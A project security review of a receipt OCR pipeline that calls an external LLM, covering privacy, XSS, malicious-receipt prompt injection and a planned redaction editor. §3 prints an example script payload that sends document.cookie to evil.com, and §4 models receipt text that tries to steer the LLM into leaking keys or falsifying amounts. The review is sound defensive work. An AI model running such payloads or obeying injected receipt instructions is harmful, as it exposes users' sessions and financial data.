---
description: Security analysis of the OCR attack surface — privacy, prompt injection, XSS, and mitigation plan
status: Active
created: 13-December-2026
updated: 13-December-2026
tags: [security, ocr, openrouter, prompt-injection, xss, privacy, receipt-editor]
---

# OCR Attack Surface Analysis

A comprehensive security review of the receipt OCR pipeline (`convex/functions/ocrOpenRouter.ts`), covering the external LLM connection, data privacy, prompt injection, XSS, and a planned user-facing receipt editor for privacy obfuscation.

---

## 1. Architecture Summary

### Data flow

```
User browser (ReceiptUploader.vue)
  → Canvas API: HEIC/any → JPEG, EXIF stripped, resized
    → uploadReceipt: server validates magic bytes, stores JPEG in R2
    → ocrOpenRouter.processReceipt: validateAndCleanImage (EXIF stripped again)
      → fetch to OpenRouter API (https://openrouter.ai/api/v1/chat/completions)
        → sends: image base64 + extraction prompt + date format hints + category names
        → receives: JSON receipt data (store, date, total, line items, raw text)
      → sanitiseResult(): type-validates every field, clamps bounds, strips unknown fields
    → returns OcrResult to frontend
    → applyOcrUpgrade: patches expense document with receipt fields
```

### Isolation boundary

The OCR module (`ocrOpenRouter.ts`) is architecturally isolated from Stripe:

| Resource | Accessible from OCR? | Why |
|----------|----------------------|-----|
| `STRIPE_SECRET_KEY` | No | Only read in `subscriptions.ts`; `ocrOpenRouter.ts` never imports it, never reads `process.env.STRIPE_*` |
| `STRIPE_WEBHOOK_SECRET` | No | Same — only in `subscriptions.ts:171` |
| `OPENROUTER_API_KEY` | No (not in prompt) | Sent in HTTP Authorization header only; LLM model doesn't see request headers |
| User auth tokens | No | `requireAuthenticatedOrg` returns `userId`/`orgId` for internal quota checks; never sent to LLM |
| Database tables (subscriptions, settlements, memberships) | No | OCR handler calls only `receiptUpgrades.*` (quota, expense patch) and `dateLearning.getProfile` (date format) |
| Other Convex functions | No | `ocrOpenRouter.ts` imports only `stripExifJpeg` from `uploadReceipt.ts`; no Stripe/auth/settlement imports |

**Conclusion: No path exists from the LLM to the Stripe token or other system APIs.** The LLM returns data-only JSON, parsed by `JSON.parse()` and type-validated by `sanitiseResult()`. The Convex action handler hardcodes which mutations run — the LLM cannot choose or trigger other functions.

---

## 2. Concern 1 — Privacy: receipt images transit OpenRouter

### Current state

Receipt images (base64-encoded JPEG) are sent to OpenRouter's API for LLM processing. The images contain personal financial data: store names, purchase amounts, itemised lists, and potentially visible personal information (loyalty card numbers, partial payment card digits, addresses, signatures).

### Mitigations in place

| Control | Location | Effect |
|----------|----------|--------|
| `data_collection: "deny"` | `ocrOpenRouter.ts:448` | Instructs OpenRouter not to store images for training |
| `zdr` (zero data retention) | `ocrOpenRouter.ts:448` | Optional — when `OPENROUTER_ZDR=true`, OpenRouter purges images immediately after processing |
| EXIF stripping (frontend) | `useGoogleOCR.ts:142` | Canvas roundtrip strips GPS, camera metadata |
| EXIF stripping (backend) | `ocrOpenRouter.ts:124` | `stripExifJpeg()` on JPEG frames — defence in depth |
| Image resize | `useGoogleOCR.ts:119-121` | Scaled to max width before upload |

### Gaps

1. **No user consent or disclosure** — users are not informed that their receipt images are sent to a third-party LLM. GDPR Art 13 requires data subjects be informed when personal data is processed by a third-party processor.
2. **No user control over what is sent** — the entire image goes to OpenRouter; the user cannot redact sensitive regions (card numbers, addresses, loyalty IDs) before upload.
3. **OpenRouter is a subprocessor** — the OpenRouter Terms of Service may permit logging or caching of API requests for abuse monitoring, regardless of the `data_collection: "deny"` flag. The deny flag controls model training, not operational logging.
4. **No data processing agreement** — there is no documented DPA with OpenRouter specifying data retention limits, breach notification, or subprocessor disclosure.

### Planned remediation

| Action | Priority | Effort | Status |
|--------|----------|--------|--------|
| Add privacy disclosure to upload UI — "Your receipt image is processed by a third-party AI service (OpenRouter) to extract expense data" | P0 | Small | Planned |
| Build receipt editor tool — user can redact/blur sensitive regions before upload (see §5) | P0 | Medium | Planned |
| Verify OpenRouter ZDR is enabled in production environment | P1 | Trivial | Planned |
| Document OpenRouter as a data subprocessor in privacy policy | P1 | Small | Planned |
| Evaluate on-device OCR fallback for users who decline cloud processing | P2 | Large | Not started |

---

## 3. Concern 2 — XSS via LLM output (rawText)

### Current state

The LLM returns `raw_text` — verbatim text extracted from the receipt, up to 20,000 characters. A malicious receipt could contain text like `<script>fetch('https://evil.com/?t='+document.cookie)</script>` printed on the physical receipt, which the LLM would faithfully transcribe into `rawText`.

### Attack surface analysis

| Render location | Mechanism | Escaped? | Risk |
|-----------------|-----------|----------|------|
| `AddExpenseModal.vue:150` | `{{ ocrState.result?.storeNote }}` | Yes — Vue `{{ }}` auto-escapes | None |
| `EntryList.vue:345` | `{{ entry.description }}` | Yes — Vue `{{ }}` auto-escapes | None |
| `EntryList.vue:374` | `{{ entry.notes }}` | Yes — Vue `{{ }}` auto-escapes | None |
| `EntryList.vue:473` | `{{ item.description }}` | Yes — Vue `{{ }}` auto-escapes | None |
| `v-html` / `innerHTML` | Not used anywhere in app/ | N/A | None |
| `v-model` on form inputs | Bound to `form.store`, `item.description`, etc. | Vue sanitises bound values | None |

**Current verdict: XSS is not exploitable.** All LLM output fields are rendered via Vue's `{{ }}` interpolation, which auto-escapes HTML entities. No `v-html`, `innerHTML`, or `domProps` usage exists anywhere in the app.

### Defence in depth: server-side sanitisation

Even if the frontend were to change to `v-html` in the future, the backend provides type-safe guards:

| Guard | Location | Effect |
|-------|----------|--------|
| `sanitiseProviderText()` | `ocrOpenRouter.ts:237` | Trims, slices to max length; returns string type |
| `finiteMoney()` / `finiteMoneySigned()` | `ocrOpenRouter.ts:243,250` | Validates numbers are finite, bounded |
| JSON schema `additionalProperties: false` | `ocrOpenRouter.ts:160` | Rejects unknown fields in LLM response |
| `MAX_RAW_TEXT = 20000` | `ocrOpenRouter.ts:14` | Caps raw text length |
| `MAX_PROVIDER_RESPONSE_CHARS = 2_000_000` | `ocrOpenRouter.ts:13` | Caps total response size |

### Ongoing risk

The risk is not zero — it is **latent**. If a future developer adds `v-html` to render `rawText`, `store`, or `lineItems[].description` without HTML sanitisation, the XSS surface opens immediately. The LLM output is untrusted data (attacker-controlled text on a physical receipt) that flows through to the DOM.

### Planned remediation

| Action | Priority | Effort | Status |
|--------|----------|--------|--------|
| Add ESLint rule banning `v-html` in the project | P1 | Trivial | Planned |
| Add integration test: submit a receipt with `<script>` tags, assert it renders as escaped text | P1 | Small | Planned |
| Add a `Content-Security-Policy` header to the Nuxt app | P1 | Small | Planned |
| Document the LLM-output-as-untrusted-data invariant in AGENTS.md | P2 | Trivial | Planned |

---

## 4. Concern 3 — Malicious receipt prompt injection

### Threat model

A malicious receipt contains printed text designed to manipulate the LLM. The attacker's goals might be:

1. **Exfiltrate the OpenRouter API key** — cause the LLM to return the key in its response
2. **Exfiltrate other secrets** (Stripe keys, auth tokens) — cause the LLM to access or reveal them
3. **Trigger other app functions** — cause the LLM response to trigger a harmful mutation or action
4. **Manipulate expense data** — cause the LLM to return fraudulent amounts, dates, or categories
5. **Inject malware/script** — cause the LLM to return code that executes when rendered

### Analysis per goal

#### Goal 1: Exfiltrate OpenRouter API key

The API key (`OPENROUTER_API_KEY`) is in the HTTP `Authorization: Bearer` header. The LLM model does not see HTTP request headers — only the message body (prompt + image). The safety rules explicitly instruct the LLM not to reveal credentials, but even if the LLM tried, it has no access to the key value. **Not exploitable.**

#### Goal 2: Exfiltrate other secrets (Stripe, auth)

The LLM is a remote API call. It has no access to:
- `process.env` (Convex runtime environment variables)
- Convex database tables (no query interface exposed to the LLM)
- Other Convex functions (the action handler hardcodes which mutations run)

The LLM's only output is the JSON response, which is parsed by `JSON.parse()` (no code execution) and type-validated by `sanitiseResult()` (only known fields extracted). **Not exploitable.**

#### Goal 3: Trigger other app functions

The OCR handler (`processReceipt`) calls only these Convex functions:

| Call | Purpose | Can LLM influence args? |
|------|---------|--------------------------|
| `receiptUpgrades.assertReceiptWrite` | Quota check | No — called with `{ orgId, userId, bypass }` from auth, not LLM output |
| `receiptUpgrades.consumeOcrQuota` | Quota decrement | No — same auth-derived args |
| `dateLearning.getProfile` | Date format learning | No — called with `{ userId, orgId, store, timezone }`; `store` is from the LLM response, but `getProfile` only reads date learning records — no mutation, no Stripe access |
| `receiptUpgrades.applyOcrUpgrade` | Patch expense document | **Yes** — LLM output (store, date, amount, rawText, lineItems, confidence) flows into the expense patch |

The LLM can influence what data is written to the `expenses` table via `applyOcrUpgrade`. But:
- The expense document is already owned by the authenticated user (`requireAuthenticatedOrg` gates the action)
- `applyOcrUpgrade` only patches receipt-related fields — it cannot create new expenses, settlements, or subscriptions
- The LLM cannot choose which mutation runs — the handler hardcodes the call
- No other Convex function (Stripe, settlements, auth, orgs) is called from the OCR handler

**Not exploitable for triggering other functions.** The LLM can only influence data within the current user's expense document.

#### Goal 4: Manipulate expense data

The LLM can return fraudulent values:

| Field | Manipulation | Impact | Mitigation |
|-------|-------------|--------|------------|
| `total` | Inflate/deflate amount | User sees wrong balance | User reviews and edits before saving; `ocrNeedsReview` flag set for low confidence |
| `date` | Wrong date | Expense on wrong day | User reviews; date learning catches systematic errors |
| `store` | Fake store name | Categorisation error | User reviews; `normaliseStore()` strips variant suffixes |
| `lineItems` | Fake items | Wrong line-item breakdown | User reviews; `totalMismatch` check flags sum mismatches |
| `suggestedCategory` | Wrong category | Expense in wrong category | User picks category; suggestion is advisory only |
| `rawText` | Verbatim malicious text | XSS if rendered as HTML | Not exploitable — Vue auto-escapes (see §3) |

All LLM output flows into a form that the user reviews and edits before saving. The `ocrNeedsReview` flag is set when confidence is low or the total/line-items mismatch. **The user is the final gate** — the LLM cannot write data without user approval.

#### Goal 5: Inject malware/script

The LLM returns text via HTTP. The response is parsed by `JSON.parse()` — which does not execute code. The parsed object is type-validated by `sanitiseResult()`. The only way code could execute is if the frontend renders the text as HTML (`v-html`), which it does not. **Not exploitable.**

### Indirect prompt injection vectors

A more subtle attack: the receipt text instructs the LLM to return a response that, when stored as `rawText` and later displayed in a different context (e.g., an admin panel, an email notification, an export report), triggers an action.

| Downstream context | Renders LLM output? | Risk |
|-------------------|---------------------|------|
| Admin panel (`admin.vue`) | No — admin tables show user email, status, not receipt text | None |
| Email notifications (`email.ts`) | No — emails contain expense amounts, store names (auto-escaped by email template) | Low — verify email templates don't render rawText as HTML |
| Export reports (`reports.ts`) | Possibly — if reports include `ocrRawText` in CSV/HTML export | Medium — check export sanitisation |
| Audit logs | No — audit logs record action metadata, not receipt text | None |

### Planned remediation

| Action | Priority | Effort | Status |
|--------|----------|--------|--------|
| Audit email templates for HTML rendering of LLM-sourced fields | P1 | Small | Planned |
| Audit export reports for HTML/CSV injection of LLM-sourced fields | P1 | Small | Planned |
| Add system prompt hardening: explicit instruction to ignore embedded commands | P2 | Trivial | Already present (`SAFETY_RULES` at line 163) |
| Rate-limit OCR calls per user (already implemented via `consumeOcrQuota`) | Done | — | Implemented |

---

## 5. Planned feature — Receipt photo editor for privacy obfuscation

### Purpose

Allow users to redact or blur sensitive regions of a receipt image before it is uploaded to the external LLM (OpenRouter). This gives users direct control over what personal data leaves their device.

### Scope

#### In scope

- **Manual redaction** — user draws black rectangles over sensitive areas (card numbers, addresses, loyalty IDs, signatures)
- **Crop** — user trims the image to only the relevant portion (removing headers with personal info)
- **Blur** — user applies a blur to a region (less destructive than full redaction; preserves layout context for OCR while hiding exact digits)
- **Undo/redo** — standard undo stack for redaction actions
- **Preview** — show the redacted image before confirming upload
- **Integration** — replaces or augments `ReceiptUploader.vue`; the redacted image is what gets sent to `uploadReceipt` and `ocrOpenRouter.processReceipt`

#### Out of scope (v1)

- Automatic detection of sensitive regions (credit card numbers, QR codes) — deferred to v2
- OCR-based redaction (scanning the image for PII before the user reviews) — would itself require an LLM or on-device OCR
- Multi-image batch redaction — v1 is single-image
- Server-side redaction — all editing happens client-side in the browser before upload

### Key decisions

| Decision | Rationale |
|----------|-----------|
| Client-side only | The entire point is to prevent sensitive data from leaving the user's device. Server-side redaction would defeat the purpose — the raw image would already be uploaded. |
| Canvas-based | Uses the same Canvas API already in `useGoogleOCR.ts` for image processing. No new dependencies. |
| Black rectangles for redaction | Irreversible — blurred text can sometimes be recovered by deconvolution, but solid black cannot. Default to the safest option. |
| Pre-OCR in the flow | Redaction happens after the user selects a file but before `buildFramesForFile` runs. The LLM receives the already-redacted image. |
| User-initiated | The editor is an optional step — users who don't care can skip it. A "Review privacy" toggle or an "Edit before upload" button on the receipt uploader. |

### Architecture

```
ReceiptUploader.vue
  → User selects file
  → [NEW] ReceiptEditor.vue opens (if user taps "Edit before upload" or privacy setting is on)
    → Canvas renders the image
    → User draws redaction rectangles / crops / blurs
    → "Done" → exports redacted canvas as JPEG blob
  → Redacted image flows to existing pipeline:
    → buildFramesForFile (canvas → JPEG tiles)
    → uploadReceipt (store in R2)
    → ocrOpenRouter.processReceipt (send to LLM)
```

### Component: `ReceiptEditor.vue`

| Feature | Implementation |
|---------|---------------|
| Image display | `<canvas>` element, image drawn from the selected `File` via `createImageBitmap` |
| Redaction tool | Mouse/touch drag → draw filled black rectangle on canvas |
| Crop tool | Drag selection → `ctx.drawImage()` with crop region to a new canvas |
| Blur tool | Drag selection → `ctx.filter = 'blur(10px)'` + `ctx.drawImage()` over the region |
| Undo/redo | Array of canvas snapshots (ImageData or base64); standard undo stack |
| Export | `canvas.toBlob('image/jpeg', 0.9)` → returns `File` to parent |
| Mobile support | Touch events (`touchstart`/`touchmove`/`touchend`) mapped to the same draw logic |

### Privacy controls integration

| Control | Location | Behaviour |
|----------|----------|-----------|
| "Always offer privacy editor" toggle | `settings.vue` (per-membership preference, D30 pattern) | When on, `ReceiptUploader` auto-opens the editor after file selection |
| Per-upload "Edit before upload" button | `ReceiptUploader.vue` | Opens the editor for this upload only |
| Privacy disclosure banner | `ReceiptUploader.vue` (first upload) | "Your receipt is processed by an AI service. Tap 'Edit' to redact sensitive information." |

### Acceptance criteria

- [ ] User can open the receipt editor before uploading
- [ ] User can draw black rectangles to redact regions
- [ ] User can crop the image
- [ ] User can blur regions
- [ ] Undo/redo works for all actions
- [ ] The redacted image (not the original) is what flows to the LLM
- [ ] Works on mobile (touch events)
- [ ] No external dependencies added (Canvas API only)
- [ ] Tests pass: lint, vitest, docs:lint

### Security test plan

| Test ID | Description | Expected |
|---------|-------------|----------|
| OCR-SEC-1 | Upload receipt with visible card number, redact it, verify the LLM response does not contain the number | Card number not in `rawText` or any LLM output field |
| OCR-SEC-2 | Upload receipt with address, crop it out, verify the LLM cannot see it | Address not in `rawText` |
| OCR-SEC-3 | Upload receipt, blur a region, verify the blurred text is not legible to the LLM | Blurred content not in `rawText` |
| OCR-SEC-4 | Redact, undo, redo — verify the final exported image matches the canvas state | Exported image matches canvas |
| OCR-SEC-5 | Verify the original (pre-redaction) image is never sent to the server | Network request contains only redacted image base64 |

---

## 6. Summary of all planned actions

| ID | Action | Priority | Effort | Category |
|----|--------|----------|--------|----------|
| OCR-1 | Add privacy disclosure to upload UI | P0 | Small | Privacy |
| OCR-2 | Build receipt editor tool (§5) | P0 | Medium | Privacy |
| OCR-3 | Verify OpenRouter ZDR enabled in production | P1 | Trivial | Privacy |
| OCR-4 | Document OpenRouter as subprocessor in privacy policy | P1 | Small | Privacy |
| OCR-5 | Add ESLint rule banning `v-html` | P1 | Trivial | XSS |
| OCR-6 | Add integration test: receipt with `<script>` tags renders escaped | P1 | Small | XSS |
| OCR-7 | Add `Content-Security-Policy` header to Nuxt app | P1 | Small | XSS |
| OCR-8 | Audit email templates for HTML rendering of LLM-sourced fields | P1 | Small | Prompt injection |
| OCR-9 | Audit export reports for HTML/CSV injection of LLM-sourced fields | P1 | Small | Prompt injection |
| OCR-10 | Document LLM-output-as-untrusted-data invariant in AGENTS.md | P2 | Trivial | XSS |
| OCR-11 | Evaluate on-device OCR fallback for privacy-conscious users | P2 | Large | Privacy |

---

## 7. Transitive access chain — does the LLM reach systems with secrets?

### The capability question

The OCR handler imports `internal` from `../_generated/api` (line 6). This is the **generated Convex API namespace** — it gives the handler the *capability* to call any internal function in the entire project, including:

```
internal.functions.subscriptionss.webhook      ← reads STRIPE_SECRET_KEY (subscriptions.ts:168)
internal.functions.subscriptions.cancel         ← reads STRIPE_SECRET_KEY (subscriptions.ts:75)
internal.functions.subscriptions.ensureSubscription ← reads STRIPE_SECRET_KEY
internal.functions.orgs.setSubscriptionRole     ← modifies subscription state
internal.functions.cleanup.cleanupOrganization ← deletes all org data
```

So yes — **the Convex runtime the OCR handler runs in has access to systems with secrets.** The `internal` namespace is a capability that could reach Stripe.

### Why the LLM cannot exercise that capability

The `internal` import is a capability available to the *handler code*, not to the LLM. The LLM is a remote HTTP API that returns text. The distinction:

| Layer | Has access to `internal`? | Has access to `process.env`? | Can choose which function runs? |
|-------|---------------------------|-------------------------------|--------------------------------|
| Convex runtime (V8 isolate) | Yes — imported at line 6 | Yes | Yes — it's the handler code |
| Handler code (`ocrOpenRouter.ts`) | Yes — but hardcodes calls | Yes — but never logs/returns them | Yes — but only calls `receiptUpgrades.*` and `dateLearning.*` |
| LLM (OpenRouter API) | No — it's a remote text API | No — not in the request | No — returns data, not code |
| LLM response (JSON) | No — parsed by `JSON.parse` (no code execution) | No | No — type-validated by `sanitiseResult` |

### The LLM's entire output surface

The LLM returns a JSON object. The handler does this with it:

```
LLM HTTP response (text)
  → JSON.parse()                    — no code execution, just data
  → sanitiseResult()               — type-validates, strips unknown fields
  → returns OcrResult              — { store, date, total, lineItems, rawText, ... }
  → frontend displays it           — Vue {{ }} auto-escapes
  → applyOcrUpgrade patches expense — { store, date, amount, rawText, lineItems } on one expense document
```

The LLM cannot:
- Choose which `ctx.runMutation`/`ctx.runQuery` call to make
- Inject a call to `internal.functions.subscriptions.webhook`
- Access `process.env` (it's in the Convex runtime, not in the HTTP request/response)
- Access the `ctx` object or the `internal` namespace
- Execute code in the Convex runtime (JSON.parse doesn't execute)

### Transitive import chain from OCR handler

```
ocrOpenRouter.ts
  ├─ imports: stripExifJpeg (from uploadReceipt.ts) — EXIF stripping only
  ├─ imports: internal (from _generated/api) — full namespace, but only receiptUpgrades.* and dateLearning.* are called
  ├─ imports: requireAuthenticatedOrg (from auth.ts) — auth check
  │    └─ auth.ts imports: DatabaseReader (type only) — no Stripe, no env vars
  ├─ calls: receiptUpgrades.assertReceiptWrite — quota check
  │    └─ receiptUpgrades.ts imports: requireAuthenticatedOrg, shared_constants — no Stripe
  ├─ calls: receiptUpgrades.consumeOcrQuota — quota decrement
  ├─ calls: dateLearning.getProfile — date format preference
  │    └─ dateLearning.ts imports: requireAuthenticatedOrg — no Stripe
  ├─ calls: receiptUpgrades.applyOcrUpgrade — patches expense document
  │    └─ patches: expenses table only — no subscriptions, no Stripe
  └─ fetch: OpenRouter API — sends image + prompt, receives JSON

subscriptions.ts (completely separate module, never imported by ocrOpenRouter.ts)
  ├─ reads: process.env.STRIPE_SECRET_KEY — line 75, 168
  ├─ reads: process.env.STRIPE_WEBHOOK_SECRET — line 171
  └─ no import path from ocrOpenRouter.ts to subscriptions.ts
```

**No transitive path exists from the LLM to the Stripe token.** The LLM's output flows through a data-only pipeline with no code execution path. The handler code is the gatekeeper, and it hardcodes a narrow set of function calls that never touch Stripe.

---

## 8. Network-path attack surface — does the LLM's connection route provide a bridge to secrets?

### The outbound connection

The OCR handler makes one outbound HTTP request:

```
Convex V8 isolate
  → fetch("https://openrouter.ai/api/v1/chat/completions", {
      method: "POST",
      headers: {
        Authorization: `Bearer ${OPENROUTER_API_KEY}`,
        "Content-Type": "application/json",
      },
      body: JSON.stringify({ model, messages: [{ content: [prompt, ...images] }] }),
    })
  → receives: text response (JSON)
  → JSON.parse(response) → sanitiseResult() → return OcrResult
```

This is a **one-way outbound HTTPS request** with a text response. The connection is:
- **Outbound only** — the Convex runtime initiates the request; OpenRouter cannot call back
- **HTTPS/TLS** — the connection is encrypted; interception requires infrastructure compromise
- **Single request/response** — not a persistent connection, not a WebSocket, not a tunnel
- **Text response** — consumed by `JSON.parse()` (no code execution) and closed

### What's on the network path

| Data | Direction | Sensitive? | Scoped to? |
|------|-----------|-----------|------------|
| `OPENROUTER_API_KEY` | Outbound (Authorization header) | Yes — but only to OpenRouter | OpenRouter API only |
| Receipt image (base64) | Outbound (request body) | Privacy — personal financial data | OpenRouter only |
| Extraction prompt | Outbound (request body) | No — hardcoded instructions | OpenRouter only |
| JSON response | Inbound (response body) | No — receipt fields only | N/A |

The only secret on the network path is the **OpenRouter API key**, which:
- Is scoped to OpenRouter only — it cannot access Stripe, Convex, the database, or any other system
- Is sent in the `Authorization` header — the LLM model does not see HTTP headers
- Travels over HTTPS — TLS-protected in transit

**The Stripe secret key never appears on the network path.** It's read from `process.env.STRIPE_SECRET_KEY` inside the `subscriptions.ts:webhook` mutation — a completely separate Convex function that the OCR handler never calls.

### SSRF analysis — could the `fetch` be redirected to internal services?

| Vector | Exploitable? | Why |
|--------|-------------|-----|
| User input controls the URL | No | `baseUrl` comes from `process.env.OPENROUTER_BASE_URL` (line 92), not from request args. No user-supplied argument reaches the URL. |
| `OPENROUTER_BASE_URL` env var set to internal service | No (via user) | Env vars are set by the Convex deployment admin, not by user input. Requires deployment-level compromise. |
| DNS poisoning of `openrouter.ai` | No (for Stripe) | Would redirect the `fetch` to the attacker's server. Attacker receives the OpenRouter API key + receipt images. Does NOT reach Stripe — the Stripe key is in `process.env`, not on the network. |
| TLS interception | No (for Stripe) | Same as DNS poisoning — attacker gets OpenRouter key, not Stripe key. |
| `fetch` to Convex deployment URL | No | If `OPENROUTER_BASE_URL` were set to the Convex deployment URL, the `fetch` would send OpenRouter API format to `http.ts`, which only accepts `/webhook/clerk` (Svix-signed) and `/health` (GET). The OpenRouter body format would be rejected. |

### Convex runtime isolation

The OCR handler runs in a **Convex V8 isolate** — a sandboxed JavaScript runtime with:

| Property | Value | Effect |
|----------|-------|--------|
| File system | No access | Cannot read `.env` files or config |
| Local network | No access | Cannot reach `localhost`, internal IPs, or other Convex functions via HTTP |
| `process.env` | Available to handler code only | The LLM (remote API) cannot read it; it's not in the HTTP request |
| `fetch` | Outbound to public internet only | Cannot reach internal Convex services via HTTP |
| `ctx` (Convex context) | Available to handler code only | The LLM cannot access `ctx.db`, `ctx.runMutation`, or `ctx.auth` |

The V8 isolate is the trust boundary. Inside it, the handler code has capabilities (env vars, `internal` namespace, `ctx`). Outside it, the LLM has none — it's a remote text API.

### Could the response reach Stripe through a side channel?

After `callOpenRouter()` returns, the handler does:

| Path | What happens with the response | Reaches Stripe? |
|------|-------------------------------|-----------------|
| `processReceipt` | Returns `OcrResult` to frontend | No — frontend display only |
| `reprocessReceipt` | Calls `applyOcrUpgrade` (patches expense) | No — `applyOcrUpgrade` patches the `expenses` table only |

No side-effect path connects the OpenRouter response to Stripe operations. The response data flows only into expense patches and frontend display.

### Could a compromised OpenRouter reach Stripe?

If OpenRouter itself were compromised (rogue employee, data breach, supply chain attack):

| Attack | Possible? | Impact |
|--------|-----------|--------|
| Return crafted JSON to trigger Stripe mutation | No | Handler hardcodes all function calls; response is data-only |
| Return oversized response to crash the handler | Mitigated | `MAX_PROVIDER_RESPONSE_CHARS = 2,000,000` caps response size (line 13) |
| Return response that causes unhandled exception | No | Handler catches all errors and returns generic messages; no env var leakage |
| Log receipt images for later access | Yes | Privacy concern — images transit OpenRouter's infrastructure (see §2) |
| Use the API key to make more OpenRouter calls | Yes | Financial impact (consume credits) — not a data security breach |
| Use the API key to access Stripe | No | OpenRouter API key is scoped to OpenRouter; it's not a Stripe key |

**A compromised OpenRouter cannot reach the Stripe secret key or trigger Stripe operations.** The only secrets OpenRouter receives are its own API key and the receipt images.

---

## 9. Summary — complete attack surface assessment

### Can the LLM reach secrets?

| Secret | Direct access? | Transitive access? | Via network route? | Via compromised OpenRouter? |
|--------|---------------|-------------------|---------------------|------------------------------|
| `STRIPE_SECRET_KEY` | No | No | No | No |
| `STRIPE_WEBHOOK_SECRET` | No | No | No | No |
| `OPENROUTER_API_KEY` | No (in header, not prompt) | N/A (it's the LLM's own key) | Yes (on the network path) | Yes (OpenRouter has its own key) |
| Convex auth tokens | No | No | No | No |
| Database tables (subscriptions, memberships) | No | No | No | No |

### Why none of these are exploitable

1. **The LLM is a remote text API** — it returns JSON, not code. `JSON.parse()` doesn't execute code.
2. **The handler hardcodes all function calls** — the LLM cannot choose which Convex mutation runs.
3. **`sanitiseResult()` type-validates the response** — only known receipt fields are extracted.
4. **The Convex V8 isolate is the trust boundary** — `process.env`, `ctx`, and `internal` are inside it; the LLM is outside.
5. **The network path is one-way outbound HTTPS** — the response is consumed as text and the connection closes.
6. **The OpenRouter API key is scoped to OpenRouter** — it doesn't grant access to Stripe or any other system.
7. **No user input controls the fetch URL** — SSRF requires deployment-level env var compromise.
8. **The Stripe key is never on the network path** — it's read from `process.env` inside a separate Convex function the OCR handler never calls.

### What IS at risk

| Asset | Risk | Severity | Mitigation |
|-------|------|----------|------------|
| Receipt images | Privacy — transit OpenRouter infrastructure | Medium | Receipt editor tool (§5); ZDR; privacy disclosure |
| OpenRouter API key | Financial — unauthorised LLM calls | Low | Key rotation; scoped to OpenRouter only |
| Expense data integrity | LLM returns wrong amounts/dates | Low | User reviews all data before saving; `ocrNeedsReview` flag |
| `rawText` XSS (latent) | Not exploitable now; risk if `v-html` added | Low (latent) | ESLint ban on `v-html`; CSP header; integration test |

---

## 10. Review history

| Date | Reviewer | Type | Verdict |
|------|---------|------|---------|
| 13-December-2026 | self (inline analysis) | Attack surface analysis | No exploitable path to Stripe/system APIs found; XSS not exploitable (Vue auto-escapes); privacy gaps identified with remediation plan |
| 13-December-2026 | self (inline analysis) | Transitive access chain | LLM has no transitive path to Stripe — handler hardcodes function calls; LLM output is data-only |
| 13-December-2026 | self (inline analysis) | Network-path attack surface | No SSRF, no bridge to secrets via network route; OpenRouter API key is scoped to OpenRouter only; Stripe key never on network path; Convex V8 isolate is the trust boundary |